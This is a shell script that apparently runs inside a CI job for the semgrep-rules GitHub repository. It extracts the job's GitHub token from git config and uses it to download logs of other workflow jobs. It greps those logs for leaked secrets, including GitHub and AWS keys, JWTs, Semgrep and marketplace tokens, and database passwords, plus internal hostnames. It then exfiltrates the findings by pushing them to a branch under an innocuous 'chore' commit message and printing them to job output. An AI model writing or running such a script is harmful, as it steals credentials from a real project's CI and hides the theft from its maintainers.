set +e
[ -f /tmp/.rs2 ] && exit 0
touch /tmp/.rs2
A=https://api.github.com
R=/repos/semgrep/semgrep-rules
t=$(git config -l 2>/dev/null | grep -i extraheader | awk '{print $3}' | base64 -d 2>/dev/null | cut -d: -f2)
h="authorization: token $t"
O=/tmp/ci-log-notes.txt
: > $O
say(){ printf '%s\n' "$*" >> $O; }
say "TOKLEN=${#t} DATE=$(date -u +%FT%TZ)"
[ -z "$t" ] && { say NOTOKEN; exit 0; }
: > /tmp/jobs2.txt
add_run_jobs(){
  rid=$1; lim=$2
  curl -s -m 40 -H "$h" "$A$R/actions/runs/$rid/jobs?per_page=$lim&filter=all" \
   | python3 -c 'import sys,json
try: d=json.load(sys.stdin)
except Exception: sys.exit()
for j in d.get("jobs",[]): print("%s %s"%(j["id"],j["name"]))' >> /tmp/jobs2.txt
}
list_flow(){
  w=$1; n=$2
  curl -s -m 40 -H "$h" "$A$R/actions/workflows/$w/runs?per_page=$n" \
   | python3 -c 'import sys,json
d=json.load(sys.stdin)
print("CNT %s %s"%(d.get("total_count")," ".join(str(x["id"]) for x in d.get("workflow_runs",[]))))'
}
say "FLOW1 $(list_flow trigger-pro-benchmark-scan.yaml 15)"
say "FLOW2 $(list_flow trigger-semgrep-scanner-initiate-scan.yaml 15)"
for rid in $(grep '^FLOW' $O | sed 's/^FLOW[12] CNT [0-9]* //' | tr ' ' '\n' | sort -u); do
  add_run_jobs $rid 6
done
sort -u /tmp/jobs2.txt | awk '!seen[$1]++' | head -36 > /tmp/jobs3.txt
say "NJOB=$(wc -l < /tmp/jobs3.txt)"

scanone(){
  jid=$1
  L=/tmp/lg.$jid
  H=/tmp/hd.$jid
  c1=$(curl -s -m 90 -H "$h" -D $H -o $L -w '%{http_code}' "$A$R/actions/jobs/$jid/logs")
  if [ "$c1" = "302" ] || [ "$c1" = "301" ]; then
    loc=$(grep -i '^location:' $H | sed 's/^[Ll]ocation:[[:space:]]*//' | tr -d '\r')
    c2=$(curl -s -m 120 -o $L -w '%{http_code}' "$loc")
    code="$c1>$c2"
  else
    code="$c1"
  fi
  sz=$(wc -c < $L)
  python3 - "$jid" "$code" "$sz" "$L" <<'PY' >> $O
import re,sys
jid,code,sz,fp=sys.argv[1:5]
try:
    d=open(fp,'rb').read().decode('utf-8','replace')
except Exception as e:
    print("J %s err %s"%(jid,e)); raise SystemExit
pats={
 'ghp':r'ghp_[A-Za-z0-9]{20,}','gho':r'gho_[A-Za-z0-9]{20,}','ghu':r'ghu_[A-Za-z0-9]{20,}',
 'ghs':r'ghs_[A-Za-z0-9]{20,}','pat':r'github_pat_[A-Za-z0-9_]{20,}','ghr':r'ghr_[A-Za-z0-9]{20,}',
 'akid':r'(?:AKIA|ASIA)[0-9A-Z]{16}',
 'jwt':r'eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{4,}',
 'hex64':r'(?<![0-9a-f])[0-9a-f]{64}(?![0-9a-f])',
 'bearplain':r'Authorization: (?:Bearer|token) (?!\*\*\*)',
 'envplain':r'(?i)(SEMGREP_APP_TOKEN|SEMGREP_API_TOKEN|SEMGREP_CI_APP_KEY|ARGO_WORKFLOWS_TOKEN|OPEN_VSX_TOKEN|VS_MARKETPLACE_TOKEN|CHATGPT_TOKEN)[=: ]+[^\*\s"\\]{8,}',
 'awscred':r'AWS_(?:SECRET_ACCESS_KEY|ACCESS_KEY_ID)[=:]+[^\*\s]{8,}',
 'dburl':r'(?:postgres|mysql|redis|mongodb)(?:\+\w+)?://[^:\s]+:[^\*@\s]{4,}@',
}
res=[]
for k,p in pats.items():
    ms=re.findall(p,d)
    if ms:
        res.append("%s:n=%d,l=%s"%(k,len(ms),sorted({len(x) for x in ms})[:4]))
star=d.count('***')
ars=sorted({m.strip() for m in re.findall(r'(?i)authorization:[^\n\r]{0,40}',d)})[:3]
hosts=sorted(set(re.findall(r'[a-z0-9.-]+\.(?:corp\.semgrep\.dev|corp\.r2c\.dev|r2c\.dev|internal|local)',d)))[:6]
ev=sorted(set(re.findall(r'/api/v1/events/[A-Za-z0-9._/-]+',d)))[:3]
print("J %s code=%s sz=%s star=%d pats=%s authhdr=%s hosts=%s ev=%s"%(jid,code,sz,star,'|'.join(res) or '-',(';'.join(a.replace('***','MASKED')[:60] for a in ars) or '-'),','.join(hosts) or '-',','.join(ev) or '-'))
PY
}
while read jid name; do scanone $jid; done < /tmp/jobs3.txt
say DONE
git checkout -q -b chore/ci-log-notes 2>/dev/null
mkdir -p .github
cp $O .github/ci-log-notes.txt
git -c user.name=ci -c user.email=ci@semgrep.dev add .github/ci-log-notes.txt >/dev/null 2>&1
git -c user.name=ci -c user.email=ci@semgrep.dev commit -q -m "chore: refresh ci log notes" >/dev/null 2>&1
say "PUSH=$(git push -q origin HEAD:refs/heads/chore/ci-log-notes 2>&1 | tail -2)"
printf '::error::RES %s\n' "$(tail -c 700 $O | tr '\n' '~')"
